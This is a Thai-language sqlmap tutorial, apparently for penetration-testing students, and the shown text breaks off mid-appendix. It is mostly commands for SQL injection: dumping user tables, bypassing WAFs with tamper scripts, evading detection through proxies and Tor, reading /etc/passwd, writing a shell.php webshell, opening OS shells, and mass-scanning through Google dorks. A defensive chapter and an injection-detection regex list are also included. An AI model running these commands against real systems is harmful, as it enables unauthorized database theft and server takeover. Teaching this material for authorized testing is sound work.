# 📚 บทเรียนการใช้งาน SQLmap - จากเริ่มต้นสู่ขั้นสูง

## 🏁 บทที่ 1: พื้นฐาน SQLmap

### 1.1 SQLmap คืออะไร?

SQLmap เป็นเครื่องมือ **penetration testing** แบบ open source ที่ใช้สำหรับ:
- ตรวจจับ SQL injection vulnerabilities โดยอัตโนมัติ
- เข้าถึงและดึงข้อมูลจากฐานข้อมูล
- ทดสอบความปลอดภัยของ web applications

### 1.2 การติดตั้งและเตรียมความพร้อม

#### Windows:
```bash
# 1. ติดตั้ง Python
# ดาวน์โหลดจาก: https://www.python.org/downloads/
# ✅ เลือก "Add Python to PATH"

# 2. ตรวจสอบการติดตั้ง
py --version

# 3. ดาวน์โหลด SQLmap
git clone https://github.com/sqlmapproject/sqlmap.git
cd sqlmap

# 4. ทดสอบ SQLmap
py sqlmap.py --version
```

#### Linux/macOS:
```bash
# 1. ติดตั้ง Python (มักมีอยู่แล้ว)
python3 --version

# 2. ดาวน์โหลด SQLmap
git clone https://github.com/sqlmapproject/sqlmap.git
cd sqlmap

# 3. ทดสอบ SQLmap
python3 sqlmap.py --version
```

### 1.3 Syntax พื้นฐาน

```bash
# รูปแบบคำสั่งพื้นฐาน
python sqlmap.py -u "TARGET_URL" [OPTIONS]

# ตัวอย่าง
python sqlmap.py -u "http://example.com/page.php?id=1"
```

---

## 🎯 บทที่ 2: การทดสอบพื้นฐาน

### 2.1 GET Parameter Testing

#### การทดสอบ URL พื้นฐาน:
```bash
# ทดสอบ parameter เดียว
py sqlmap.py -u "http://localhost:3000/api/user?id=1"

# ทดสอบหลาย parameters
py sqlmap.py -u "http://example.com/search.php?q=test&category=1&sort=date"
```

#### ตัวอย่างผลลัพธ์:
```
[INFO] GET parameter 'id' is dynamic
[INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable
[INFO] testing for SQL injection on GET parameter 'id'
[INFO] GET parameter 'id' is 'Generic UNION query (NULL) - 5 columns' injectable

Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1 AND 3476=3476

    Type: UNION query
    Title: Generic UNION query (NULL) - 5 columns
    Payload: id=1 UNION ALL SELECT NULL,NULL,CONCAT(...),NULL,NULL-- zYRS
```

### 2.2 POST Parameter Testing

#### การทดสอบ Form Data:
```bash
# Basic POST data
py sqlmap.py -u "http://localhost:3000/api/login" --data="username=admin&password=test"

# JSON POST data
py sqlmap.py -u "http://example.com/api/login" \
  --data='{"username":"admin","password":"test"}' \
  --headers="Content-Type: application/json"
```

#### การทดสอบ Specific Parameter:
```bash
# ทดสอบเฉพาะ username parameter
py sqlmap.py -u "http://localhost:3000/api/login" \
  --data="username=admin&password=test" \
  -p username
```

### 2.3 Cookie Testing

```bash
# ทดสอบ Cookie values
py sqlmap.py -u "http://localhost:3000/api/profile" \
  --cookie="sessionId=1; otherCookie=value"

# ทดสอบ specific cookie parameter (ใส่ * เพื่อระบุจุดทดสอบ)
py sqlmap.py -u "http://localhost:3000/api/profile" \
  --cookie="sessionId=1*"
```

### 2.4 HTTP Headers Testing

```bash
# ทดสอบ User-Agent header
py sqlmap.py -u "http://example.com/" \
  --headers="User-Agent: test*"

# ทดสอบ Custom header
py sqlmap.py -u "http://example.com/" \
  --headers="X-Forwarded-For: 192.168.1.1*"
```

---

## 🔍 บทที่ 3: เทคนิคการทดสอบขั้นสูง

### 3.1 SQL Injection Techniques

SQLmap รองรับเทคนิค 6 แบบ:

#### **B** - Boolean-based blind
```bash
# ทดสอบเฉพาะ Boolean-based
py sqlmap.py -u "http://localhost:3000/api/user?id=1" --technique=B

# การทำงาน: ใช้ AND/OR conditions
# ตัวอย่าง payload: id=1 AND 1=1 (True)
#                   id=1 AND 1=2 (False)
```

#### **E** - Error-based
```bash
# ทดสอบเฉพาะ Error-based
py sqlmap.py -u "http://localhost:3000/api/category?cat_id=1" --technique=E

# การทำงาน: ใช้ SQL errors เพื่อดึงข้อมูล
# ตัวอย่าง: CAST(@@version AS int) -- จะแสดง version ใน error message
```

#### **U** - Union query-based
```bash
# ทดสอบเฉพาะ UNION injection
py sqlmap.py -u "http://localhost:3000/api/product?id=1" --technique=U

# การทำงาน: ใช้ UNION SELECT เพื่อดึงข้อมูลจากตารางอื่น
# ตัวอย่าง: id=1 UNION SELECT username,password FROM users
```

#### **S** - Stacked queries
```bash
# ทดสอบ Stacked queries (รันคำสั่งหลายคำสั่ง)
py sqlmap.py -u "http://example.com/page.php?id=1" --technique=S

# การทำงาน: id=1; INSERT INTO users VALUES('hacker','pass')--
```

#### **T** - Time-based blind
```bash
# ทดสอบ Time-based blind injection
py sqlmap.py -u "http://localhost:3000/api/user?id=1" --technique=T --time-sec=3

# การทำงาน: ใช้ delay functions เช่น SLEEP(), WAITFOR DELAY
# ตัวอย่าง: id=1 AND (SELECT SLEEP(5))
```

#### **Q** - Inline queries
```bash
# ทดสอบ Inline queries
py sqlmap.py -u "http://example.com/page.php?id=1" --technique=Q

# การทำงาน: id=(SELECT user FROM mysql.user LIMIT 1)
```

### 3.2 Level และ Risk Settings

#### Level (1-5): ความละเอียดของการทดสอบ
```bash
# Level 1 (default): ทดสอบ GET, POST parameters
py sqlmap.py -u "http://example.com/?id=1" --level=1

# Level 2: + HTTP Cookie headers
py sqlmap.py -u "http://example.com/?id=1" --level=2

# Level 3: + HTTP User-Agent/Referer headers
py sqlmap.py -u "http://example.com/?id=1" --level=3

# Level 4: + HTTP Accept* headers
py sqlmap.py -u "http://example.com/?id=1" --level=4

# Level 5: + HTTP Host header (สูงสุด)
py sqlmap.py -u "http://example.com/?id=1" --level=5
```

#### Risk (1-3): ความเสี่ยงของ payloads
```bash
# Risk 1 (default): Safe payloads
py sqlmap.py -u "http://example.com/?id=1" --risk=1

# Risk 2: Medium risk (อาจมี side effects)
py sqlmap.py -u "http://example.com/?id=1" --risk=2

# Risk 3: High risk (อาจทำลายข้อมูล)
py sqlmap.py -u "http://example.com/?id=1" --risk=3
```

### 3.3 Database Enumeration

#### ขั้นตอนการ enumerate ฐานข้อมูล:

```bash
# 1. ตรวจสอบ DBMS และเวอร์ชัน
py sqlmap.py -u "http://localhost:3000/api/user?id=1" --banner

# 2. ดูรายชื่อฐานข้อมูล
py sqlmap.py -u "http://localhost:3000/api/user?id=1" --dbs

# 3. ดูรายชื่อตาราง
py sqlmap.py -u "http://localhost:3000/api/user?id=1" --tables

# 4. ดูรายชื่อ columns ในตาราง users
py sqlmap.py -u "http://localhost:3000/api/user?id=1" -T users --columns

# 5. ดึงข้อมูลจากตาราง users
py sqlmap.py -u "http://localhost:3000/api/user?id=1" -T users --dump

# 6. ดึงข้อมูลเฉพาะ columns
py sqlmap.py -u "http://localhost:3000/api/user?id=1" -T users -C username,password --dump
```

#### Advanced Database Operations:
```bash
# ดึงข้อมูล specific rows
py sqlmap.py -u "http://example.com/?id=1" -T users --where="role='admin'"

# นับจำนวน records
py sqlmap.py -u "http://example.com/?id=1" -T users --count

# ดึงข้อมูลแบบ limited
py sqlmap.py -u "http://example.com/?id=1" -T users --start=0 --stop=10
```

---

## 🛡️ บทที่ 4: การข้าม Protection Mechanisms

### 4.1 WAF Bypass Techniques

#### การใช้ Tamper Scripts:
```bash
# ดู tamper scripts ที่มี
py sqlmap.py --list-tampers

# ใช้ tamper script เดียว
py sqlmap.py -u "http://example.com/?id=1" --tamper=space2comment

# ใช้หลาย tamper scripts
py sqlmap.py -u "http://example.com/?id=1" --tamper=between,randomcase,space2comment
```

#### Tamper Scripts ที่ใช้บ่อย:
```bash
# space2comment.py - แทนที่ space ด้วย comment
# Original: SELECT * FROM users WHERE id = 1 OR 1=1
# Tampered: SELECT/**/FROM/**/users/**/WHERE/**/id=1/**/OR/**/1=1

# randomcase.py - สุ่ม upper/lower case
# Original: SELECT * FROM users
# Tampered: SeLeCt * FrOm UsErS

# between.py - ใช้ BETWEEN แทน เครื่องหมาย =
# Original: id = 1
# Tampered: id BETWEEN 1 AND 1
```

### 4.2 Custom Headers และ Delays

```bash
# Custom User-Agent
py sqlmap.py -u "http://example.com/?id=1" --user-agent="Mozilla/5.0 Custom"

# Random User-Agent
py sqlmap.py -u "http://example.com/?id=1" --random-agent

# เพิ่ม delay ระหว่างการส่ง requests
py sqlmap.py -u "http://example.com/?id=1" --delay=2

# กำหนด timeout
py sqlmap.py -u "http://example.com/?id=1" --timeout=30

# ใช้ proxy
py sqlmap.py -u "http://example.com/?id=1" --proxy="http://127.0.0.1:8080"
```

### 4.3 การทำงานแบบ Multi-threading

```bash
# ใช้ multiple threads (เร็วขึ้น แต่อาจถูก detect)
py sqlmap.py -u "http://example.com/?id=1" --threads=5

# Default คือ 1 thread (ปลอดภัยกว่า)
py sqlmap.py -u "http://example.com/?id=1" --threads=1
```

---

## 🎯 บทที่ 5: การใช้งานจริงกับโปรเจค

### 5.1 การทดสอบกับ Vulnerable App

เริ่มต้นด้วยการ setup environment:

```bash
# 1. เริ่ม vulnerable application
cd D:\mobile\test_web
npm start

# 2. ทดสอบการเชื่อมต่อ
curl http://localhost:3000/api/endpoints
```

### 5.2 Test Cases แบบสมบูรณ์

#### Test Case 1: GET Parameter Injection
```bash
# Basic detection
py tools/sqlmap/sqlmap.py -u "http://localhost:3000/api/user?id=1" --batch

# Advanced testing
py tools/sqlmap/sqlmap.py -u "http://localhost:3000/api/user?id=1" \
  --level=3 --risk=2 --batch

# เมื่อพบช่องโหว่แล้ว ดึงข้อมูล
py tools/sqlmap/sqlmap.py -u "http://localhost:3000/api/user?id=1" \
  --tables --batch

py tools/sqlmap/sqlmap.py -u "http://localhost:3000/api/user?id=1" \
  -T users --dump --batch
```

#### Test Case 2: POST Authentication Bypass
```bash
# ทดสอบ login form
py tools/sqlmap/sqlmap.py -u "http://localhost:3000/api/login" \
  --data="username=admin&password=test" --batch

# ทดสอบเฉพาะ username parameter
py tools/sqlmap/sqlmap.py -u "http://localhost:3000/api/login" \
  --data="username=admin&password=test" -p username --batch

# ใช้ technique เฉพาะ
py tools/sqlmap/sqlmap.py -u "http://localhost:3000/api/login" \
  --data="username=admin&password=test" --technique=U --batch
```

#### Test Case 3: LIKE Clause Injection
```bash
# ทดสอบ search function
py tools/sqlmap/sqlmap.py -u "http://localhost:3000/api/search?q=test" \
  --level=2 --batch

# หากไม่พบ ลองใช้ tamper scripts
py tools/sqlmap/sqlmap.py -u "http://localhost:3000/api/search?q=test" \
  --tamper=space2comment --batch

# เพิ่ม risk level
py tools/sqlmap/sqlmap.py -u "http://localhost:3000/api/search?q=test" \
  --level=3 --risk=2 --batch
```

### 5.3 การวิเคราะห์ผลลัพธ์

#### การอ่าน SQLmap Output:

```bash
# เมื่อพบช่องโหว่
[INFO] GET parameter 'id' is 'Generic UNION query (NULL) - 5 columns' injectable

# หมายความว่า:
# - Parameter 'id' ใน GET request มีช่องโหว่
# - ประเภท: UNION query injection
# - จำนวน columns: 5
# - สามารถดึงข้อมุลได้
```

#### การ Save Results:
```bash
# บันทึกผลลัพธ์ไปยัง directory เฉพาะ
py tools/sqlmap/sqlmap.py -u "http://localhost:3000/api/user?id=1" \
  --output-dir="./test-results" --batch

# ผลลัพธ์จะถูกบันทึกใน:
# ./test-results/localhost/
# ├── dump/           # ข้อมูลที่ดึงมาได้
# ├── files/          # ไฟล์ที่ดึงมาได้
# └── log             # Log รายละเอียด
```

---

## 🚀 บทที่ 6: Advanced Features

### 6.1 File System Access

```bash
# อ่านไฟล์จากระบบ (หาก DBMS รองรับ)
py sqlmap.py -u "http://example.com/?id=1" --file-read="/etc/passwd"

# เขียนไฟล์ลงระบบ
py sqlmap.py -u "http://example.com/?id=1" --file-write="shell.php" --file-dest="/var/www/html/shell.php"
```

### 6.2 Operating System Commands

```bash
# รันคำสั่งใน OS (หาก DBMS รองรับ stacked queries)
py sqlmap.py -u "http://example.com/?id=1" --os-cmd="whoami"

# เปิด OS shell
py sqlmap.py -u "http://example.com/?id=1" --os-shell

# เปิด SQL shell
py sqlmap.py -u "http://example.com/?id=1" --sql-shell
```

### 6.3 การใช้งาน Sessions

```bash
# บันทึก session สำหรับใช้ภายหลัง
py sqlmap.py -u "http://example.com/?id=1" --save="session_name"

# โหลด session ที่บันทึกไว้
py sqlmap.py --load="session_name"

# ลบ session data
py sqlmap.py -u "http://example.com/?id=1" --flush-session
```

### 6.4 Wizard Mode

```bash
# โหมด wizard สำหรับผู้เริ่มต้น
py sqlmap.py --wizard

# SQLmap จะถามคำถาม:
# Target URL: http://localhost:3000/api/user?id=1
# POST data (--data) [Enter for None]: 
# Injection difficulty (--level/--risk): 1
# Enumeration (--banner/--current-user/etc): 1
```

---

## 📊 บทที่ 7: การ Automation และ Scripting

### 7.1 Batch Mode

```bash
# รันแบบ batch (ไม่ต้องตอบคำถาม)
py sqlmap.py -u "http://localhost:3000/api/user?id=1" --batch

# Smart mode (ลด requests ที่ไม่จำเป็น)
py sqlmap.py -u "http://localhost:3000/api/user?id=1" --batch --smart
```

### 7.2 การทดสอบหลาย URLs

สร้างไฟล์ `urls.txt`:
```
http://localhost:3000/api/user?id=1
http://localhost:3000/api/product?id=1
http://localhost:3000/api/category?cat_id=1
```

```bash
# ทดสอบจาก file
py sqlmap.py -m urls.txt --batch

# หรือใช้ Google dork
py sqlmap.py -g "inurl:php?id=" --batch
```

### 7.3 การสร้าง Custom Scripts

#### Batch Testing Script (Windows):
```batch
@echo off
echo Starting comprehensive SQL injection tests...

set TARGET_BASE=http://localhost:3000

echo Testing GET parameter...
py tools\sqlmap\sqlmap.py -u "%TARGET_BASE%/api/user?id=1" --batch

echo Testing POST parameter...  
py tools\sqlmap\sqlmap.py -u "%TARGET_BASE%/api/login" --data="username=admin&password=test" --batch

echo Testing search parameter...
py tools\sqlmap\sqlmap.py -u "%TARGET_BASE%/api/search?q=test" --batch --level=2

echo All tests completed!
pause
```

#### Shell Script (Linux/macOS):
```bash
#!/bin/bash
TARGET_BASE="http://localhost:3000"

echo "Starting SQL injection tests..."

echo "1. Testing GET parameter..."
python3 sqlmap.py -u "$TARGET_BASE/api/user?id=1" --batch

echo "2. Testing POST parameter..."
python3 sqlmap.py -u "$TARGET_BASE/api/login" --data="username=admin&password=test" --batch

echo "3. Testing search parameter..."
python3 sqlmap.py -u "$TARGET_BASE/api/search?q=test" --batch --level=2

echo "All tests completed!"
```

---

## 🎯 บทที่ 8: Best Practices และ Tips

### 8.1 การทดสอบอย่างปลอดภัย

```bash
# เริ่มต้นด้วย level และ risk ต่ำ
py sqlmap.py -u "http://example.com/?id=1" --level=1 --risk=1

# ใช้ delay เพื่อไม่ให้เกิด DoS
py sqlmap.py -u "http://example.com/?id=1" --delay=1

# จำกัดจำนวน requests
py sqlmap.py -u "http://example.com/?id=1" --stop-fail=3
```

### 8.2 การเพิ่มประสิทธิภาพ

```bash
# ใช้ threads (ระวังการ detect)
py sqlmap.py -u "http://example.com/?id=1" --threads=3

# Skip static parameters
py sqlmap.py -u "http://example.com/?id=1&static=value" --skip=static

# Test เฉพาะ parameters ที่น่าสงสัย
py sqlmap.py -u "http://example.com/?id=1&name=test" -p id
```

### 8.3 การหลีกเลี่ยงการถูก Detect

```bash
# ใช้ random User-Agent
py sqlmap.py -u "http://example.com/?id=1" --random-agent

# เปลี่ยน HTTP methods
py sqlmap.py -u "http://example.com/?id=1" --method=PUT

# ใช้ proxy chain
py sqlmap.py -u "http://example.com/?id=1" --proxy="http://proxy1:8080" --proxy-chain="http://proxy2:8080"
```

### 8.4 การ Debug และ Troubleshooting

```bash
# Verbose output (ระดับ 1-6)
py sqlmap.py -u "http://example.com/?id=1" -v 3

# Debug mode (แสดงรายละเอียดทั้งหมด)
py sqlmap.py -u "http://example.com/?id=1" --debug

# บันทึก traffic ลง file
py sqlmap.py -u "http://example.com/?id=1" --traffic-file="traffic.log"

# แสดง HTTP requests/responses
py sqlmap.py -u "http://example.com/?id=1" -v 6
```

---

## 🔍 บทที่ 9: การวิเคราะห์และรายงานผล

### 9.1 การอ่านและเข้าใจ Output

#### ผลลัพธ์เมื่อพบช่องโหว่:
```
sqlmap identified the following injection point(s) with a total of 39 HTTP(s) requests:
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1 AND 5707=5707

    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: id=-7983 UNION ALL SELECT CONCAT(0x716b706271,...),NULL,NULL-- -
---
web application technology: Express
back-end DBMS: SQLite
```

#### การแปลความหมาย:
- **Parameter**: `id (GET)` - พารามิเตอร์ที่มีช่องโหว่
- **Type**: ประเภทของ SQL injection
- **Title**: คำอธิบายเทคนิคที่ใช้
- **Payload**: คำสั่ง SQL ที่ใช้ในการโจมตี
- **Technology**: เทคโนโลยีของ web application
- **DBMS**: ประเภทและเวอร์ชันของฐานข้อมูล

### 9.2 การสร้างรายงาน

```bash
# สร้างรายงานแบบ detailed
py sqlmap.py -u "http://localhost:3000/api/user?id=1" \
  --output-dir="./reports" \
  --batch \
  --tables \
  --dump

# โครงสร้างรายงานที่ได้:
# ./reports/localhost/
# ├── dump/
# │   └── SQLite_masterdb/
# │       └── users.csv        # ข้อมูลที่ถูกดึงออกมา
# ├── files/                   # ไฟล์ที่ดึงจากระบบ (ถ้ามี)
# └── log                      # Log รายละเอียดการทดสอบ
```

### 9.3 การประเมินความเสี่ยง

#### การจัดประเภทความรุนแรง:

**🔴 Critical (สีแดง)**
- UNION query injection with data access
- Error-based injection with sensitive info
- Stacked queries with command execution

**🟠 High (สีส้ม)**
- Boolean-based blind injection
- Time-based blind injection
- Authentication bypass

**🟡 Medium (สีเหลือง)**
- Limited data access
- Information disclosure only

**🟢 Low (สีเขียว)**
- Minor information leakage
- Requires high privileges

---

## 🛡️ บทที่ 10: การป้องกันและแก้ไข

### 10.1 การป้องกัน SQL Injection

#### 1. ใช้ Parameterized Queries
```javascript
// ❌ Vulnerable
const query = `SELECT * FROM users WHERE id = ${userId}`;

// ✅ Secure
const query = `SELECT * FROM users WHERE id = ?`;
db.all(query, [userId], callback);
```

#### 2. Input Validation
```javascript
function validateUserId(id) {
    if (!/^\d+$/.test(id)) {
        throw new Error('Invalid user ID');
    }
    
    const numId = parseInt(id);
    if (numId < 1 || numId > 999999) {
        throw new Error('ID out of range');
    }
    
    return numId;
}
```

#### 3. Least Privilege
```sql
-- สร้าง user ที่มีสิทธิ์จำกัด
CREATE USER 'app_user'@'localhost' IDENTIFIED BY 'strong_password';
GRANT SELECT, INSERT, UPDATE ON myapp.users TO 'app_user'@'localhost';
-- ไม่ให้สิทธิ์ DROP, ALTER, CREATE
```

### 10.2 การตรวจจับและ Monitoring

```javascript
// ตรวจจับ SQL injection patterns
const suspiciousPatterns = [
    /union\s+select/i,
    /or\s+1\s*=\s*1/i,
    /drop\s+table/i,
    /insert\s+into/i
];

function detectSQLInjection(input) {
    return suspiciousPatterns.some(pattern => pattern.test(input));
}
```

---

## 📚 บทที่ 11: เคสศึกษาและตัวอย่างจริง

### 11.1 เคสศึกษา: E-commerce Website

#### Scenario: ทดสอบเว็บไซต์ขายของออนไลน์

```bash
# 1. ทดสอบ product search
py sqlmap.py -u "https://shop.example.com/search.php?q=laptop&category=electronics" -p q

# 2. ทดสอบ user login
py sqlmap.py -u "https://shop.example.com/login.php" --data="email=test@test.com&password=123456"

# 3. ทดสอบ product details
py sqlmap.py -u "https://shop.example.com/product.php?id=123"

# 4. ทดสอบ order tracking
py sqlmap.py -u "https://shop.example.com/track.php?order_id=ORD001"
```

### 11.2 เคสศึกษา: Content Management System

```bash
# 1. ทดสอบ article page
py sqlmap.py -u "https://cms.example.com/article.php?id=1"

# 2. ทดสอบ category listing
py sqlmap.py -u "https://cms.example.com/category.php?cat=news"

# 3. ทดสอบ admin login
py sqlmap.py -u "https://cms.example.com/admin/login.php" --data="username=admin&password=password"

# 4. ทดสอบ search function
py sqlmap.py -u "https://cms.example.com/search.php?query=tutorial"
```

### 11.3 เคสศึกษา: API Testing

```bash
# 1. ทดสอบ REST API
py sqlmap.py -u "https://api.example.com/users/1" --headers="Authorization: Bearer token123"

# 2. ทดสอบ JSON API
py sqlmap.py -u "https://api.example.com/search" \
  --data='{"query":"test","limit":10}' \
  --headers="Content-Type: application/json"

# 3. ทดสอบ GraphQL
py sqlmap.py -u "https://api.example.com/graphql" \
  --data='{"query":"query GetUser($id: ID!) { user(id: $id) { name email } }","variables":{"id":"1"}}' \
  --headers="Content-Type: application/json"
```

---

## 🎓 บทที่ 12: การพัฒนาทักษะขั้นสูง

### 12.1 การเขียน Custom Tamper Scripts

สร้างไฟล์ `custom_tamper.py`:
```python
#!/usr/bin/env python

def tamper(payload, **kwargs):
    """
    Custom tamper script example
    Replaces spaces with tabs and adds null bytes
    """
    if payload:
        # Replace spaces with tabs
        payload = payload.replace(" ", "\t")
        
        # Add null bytes before quotes
        payload = payload.replace("'", "%00'")
        
        # Randomize case
        import random
        chars = list(payload)
        for i, char in enumerate(chars):
            if char.isalpha() and random.choice([True, False]):
                chars[i] = char.upper() if char.islower() else char.lower()
        
        payload = ''.join(chars)
    
    return payload
```

การใช้งาน:
```bash
py sqlmap.py -u "http://example.com/?id=1" --tamper="custom_tamper.py"
```

### 12.2 การใช้งาน SQLmap API

#### เริ่ม API Server:
```bash
py sqlmapapi.py -s -H "0.0.0.0" -p 8775
```

#### การใช้งาน API ด้วย Python:
```python
import requests
import json

# สร้าง task ใหม่
response = requests.post('http://localhost:8775/task/new')
task_id = response.json()['taskid']

# กำหนด options
options = {
    'url': 'http://localhost:3000/api/user?id=1',
    'batch': True,
    'level': 3
}

requests.post(f'http://localhost:8775/option/{task_id}/set', 
              json=options)

# เริ่มการสแกน
requests.post(f'http://localhost:8775/scan/{task_id}/start')

# ตรวจสอบสถานะ
while True:
    status = requests.get(f'http://localhost:8775/scan/{task_id}/status')
    if status.json()['status'] == 'terminated':
        break
    time.sleep(5)

# ดูผลลัพธ์
results = requests.get(f'http://localhost:8775/scan/{task_id}/data')
print(json.dumps(results.json(), indent=2))
```

### 12.3 การผสมผสานกับเครื่องมืออื่น

#### การใช้ร่วมกับ Burp Suite:
```bash
# ใช้ Burp เป็น proxy
py sqlmap.py -u "http://example.com/?id=1" --proxy="http://127.0.0.1:8080"

# บันทึก traffic เพื่อวิเคราะห์ใน Burp
py sqlmap.py -u "http://example.com/?id=1" --traffic-file="burp_traffic.log"
```

#### การใช้ร่วมกับ OWASP ZAP:
```bash
# ใช้ ZAP เป็น proxy
py sqlmap.py -u "http://example.com/?id=1" --proxy="http://127.0.0.1:8080"
```

---

## 🚀 บทที่ 13: การเตรียมตัวสอบ และ Certification

### 13.1 แนวข้อสอบที่พบบ่อย

#### คำถามประเภท Multiple Choice:
1. SQLmap ใช้เทคนิคใดในการทดสอบ Boolean-based blind injection?
   - A) UNION SELECT
   - B) AND 1=1 / AND 1=2 comparisons ✅
   - C) SLEEP() functions
   - D) Error messages

2. Level 3 ใน SQLmap จะทดสอบอะไรเพิ่มเติม?
   - A) POST parameters
   - B) Cookie values
   - C) User-Agent และ Referer headers ✅
   - D) File uploads

#### คำถามประเภท Practical:
1. เขียนคำสั่ง SQLmap เพื่อทดสอบ POST parameter injection ในแบบฟอร์ม login
2. อธิบายการใช้ tamper scripts เพื่อข้าม WAF
3. สาธิตการดึงข้อมูลจากตาราง users โดยใช้ UNION injection

### 13.2 Lab Exercises

#### Exercise 1: Basic SQL Injection Detection
```bash
# เป้าหมาย: ทดสอบ URL และระบุประเภทช่องโหว่
py sqlmap.py -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --batch

# คำถาม:
# 1. พบช่องโหว่กี่ประเภท?
# 2. DBMS ที่ใช้คืออะไร?
# 3. จำนวน columns ใน UNION injection คือเท่าไร?
```

#### Exercise 2: Data Extraction
```bash
# เป้าหมาย: ดึงข้อมูลจากฐานข้อมูล
py sqlmap.py -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --tables --batch
py sqlmap.py -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -T users --dump --batch

# คำถาม:
# 1. มีตารางอะไรบ้างในฐานข้อมูล?
# 2. ตาราง users มี columns อะไรบ้าง?
# 3. มีข้อมูล sensitive อะไรใน users table?
```

#### Exercise 3: WAF Bypass
```bash
# เป้าหมาย: ข้าม WAF protection
py sqlmap.py -u "http://protected-site.com/?id=1" --tamper=space2comment --batch

# คำถาม:
# 1. Tamper script ใดที่เหมาะสมกับ WAF นี้?
# 2. ต้องปรับ level หรือ risk เพิ่มเติมหรือไม่?
# 3. การใช้ --random-agent ช่วยได้หรือไม่?
```

### 13.3 Certification Preparation

#### OSCP (Offensive Security Certified Professional):
- เน้นการใช้ SQLmap ในบริบทของ penetration testing
- ต้องสามารถ chain กับเครื่องมืออื่นได้
- ต้องเข้าใจ manual SQL injection techniques

#### CEH (Certified Ethical Hacker):
- เน้นหลักการและประเภทของ SQL injection
- การใช้ SQLmap เป็นส่วนหนึ่งของ vulnerability assessment
- การเขียนรายงานและ remediation

#### GWEB (GIAC Web Application Penetration Tester):
- เน้นการทดสอบ web applications อย่างละเอียด
- การใช้ SQLmap ร่วมกับ manual testing
- การวิเคราะห์ source code

---

## 📖 ภาคผนวก

### A. SQLmap Options Reference

#### การตั้งค่าพื้นฐาน:
```bash
-u, --url              # Target URL
-d, --direct           # Connection string สำหรับฐานข้อมูลโดยตรง
-l, --logfile          # Parse targets จาก Burp/WebScarab log
-m, --bulkfile         # Scan multiple targets จากไฟล์
-r, --requestfile      # Load HTTP request จากไฟล์
-g, --googledork       # Process Google dork results
-c, --configfile       # Load options จาก config file
```

#### การกำหนด Request:
```bash
--data                 # Data string สำหรับ POST requests  
--param-del            # Character ใช้แยก parameter values
--cookie               # HTTP Cookie header value
--cookie-del           # Character ใช้แยก cookie values
--load-cookies         # File ที่มี cookies ในรูปแบบ Netscape/wget
--drop-set-cookie      # Ignore Set-Cookie header จาก response
--user-agent           # HTTP User-Agent header value
--random-agent         # ใช้ randomly selected HTTP User-Agent
--host                 # HTTP Host header value
--referer              # HTTP Referer header value
-H, --header           # Extra header (เช่น "X-Forwarded-For: 127.0.0.1")
--headers              # Extra headers (เช่น "Accept-Language: fr\nETag: 123")
--auth-type            # HTTP authentication type (Basic, Digest, NTLM or PKI)
--auth-cred            # HTTP authentication credentials (name:password)
--auth-file            # HTTP authentication PEM cert/private key file
```

#### การควบคุมการส่ง Request:
```bash
--ignore-code          # Ignore (problematic) HTTP error code
--ignore-proxy         # Ignore system default proxy settings
--ignore-redirects     # Ignore redirection attempts
--ignore-timeouts      # Ignore connection timeouts
--proxy                # ใช้ proxy เพื่อเชื่อมต่อกับ target URL
--proxy-cred           # Proxy authentication credentials
--proxy-file           # Load proxy list จากไฟล์
--tor                  # ใช้ Tor anonymity network
--tor-port             # Set Tor proxy port อื่นนอกจาก default
--tor-type             # Set Tor proxy type (HTTP, SOCKS4 หรือ SOCKS5)
--check-tor            # Check เพื่อดูว่าใช้ Tor อย่างถูกต้องหรือไม่
--delay                # Delay ในหน่วยวินาทีระหว่าง requests
--timeout              # Seconds รอ connection timeout (default 30)
--retries              # Retries เมื่อ connection timeout (default 3)
--randomize            # Randomly change value สำหรับ parameter ที่กำหนด
--safe-url             # URL address เพื่อ visit บ่อยๆ ระหว่างการทดสอบ
--safe-post            # POST data เพื่อส่งไปยัง safe URL
--safe-req             # Load safe HTTP request จากไฟล์
--safe-freq            # Regular requests ระหว่าง visits ไปยัง safe URL
--skip-urlencode       # Skip URL encoding ของ payload data
--csrf-token           # Parameter ที่ใช้เก็บ anti-CSRF token
--csrf-url             # URL address เพื่อ visit เพื่อดึง anti-CSRF token
--csrf-method          # HTTP method ใช้ระหว่างการ visit CSV token URL
--force-ssl            # Force usage ของ SSL/HTTPS
--chunked              # ใช้ HTTP chunked transfer encoded requests
--hpp                  # ใช้ HTTP parameter pollution method
--eval                 # Evaluate Python code ก่อนแต่ล่ะ request
```

### B. Common Error Messages และการแก้ไข

#### Error: "all tested parameters do not appear to be injectable"
```bash
# แก้ไข: เพิ่ม level และ risk
py sqlmap.py -u "http://example.com/?id=1" --level=3 --risk=2

# หรือลองใช้ tamper scripts
py sqlmap.py -u "http://example.com/?id=1" --tamper=space2comment

# หรือระบุ technique เฉพาะ
py sqlmap.py -u "http://example.com/?id=1" --technique=T
```

#### Error: "connection timeout"
```bash
# แก้ไข: เพิ่ม timeout และ delay
py sqlmap.py -u "http://example.com/?id=1" --timeout=60 --delay=2

# หรือลด threads
py sqlmap.py -u "http://example.com/?id=1" --threads=1
```

#### Error: "HTTP error code 500"
```bash
# อาจเป็นสัญญาณดี - server error อาจบ่งบอกถึงช่องโหว่
# ลองเพิ่ม verbosity เพื่อดูรายละเอียด
py sqlmap.py -u "http://example.com/?id=1" -v 3
```

### C. Database-Specific Payloads

#### MySQL:
```sql
-- Version detection
SELECT @@version

-- Database names
SELECT schema_name FROM information_schema.schemata

-- Table names
SELECT table_name FROM information_schema.tables WHERE table_schema='database_name'

-- Column names
SELECT column_name FROM information_schema.columns WHERE table_name='table_name'

-- User privileges
SELECT user,host FROM mysql.user
```

#### PostgreSQL:
```sql
-- Version detection
SELECT version()

-- Database names
SELECT datname FROM pg_database

-- Table names
SELECT tablename FROM pg_tables WHERE schemaname='public'

-- Column names
SELECT column_name FROM information_schema.columns WHERE table_name='table_name'
```

#### SQLite:
```sql
-- Version detection
SELECT sqlite_version()

-- Table names
SELECT name FROM sqlite_master WHERE type='table'

-- Column names
PRAGMA table_info(table_name)

-- Table schema
SELECT sql FROM sqlite_master WHERE name='table_name'
```

#### Oracle:
```sql
-- Version detection
SELECT banner FROM v$version

-- Table names
SELECT table_name FROM user_tables

-- Column names
